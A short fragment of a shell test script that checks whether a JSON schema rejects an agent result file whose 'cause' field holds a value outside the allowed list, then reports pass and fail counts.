check "T20 schema rejects a cause outside the list" sh -c "! jq '.cause=\"magic\"' '$T19/allowed/iter/output/agent-result.json' | python3 -I -c \"import json,jsonschema,sys; jsonschema.validate(json.load(sys.stdin), json.load(open(sys.argv[1])))\" '$SCHEMA' 2>/dev/null"

echo
echo "$pass passed, $failn failed"
[ "$failn" = 0 ]
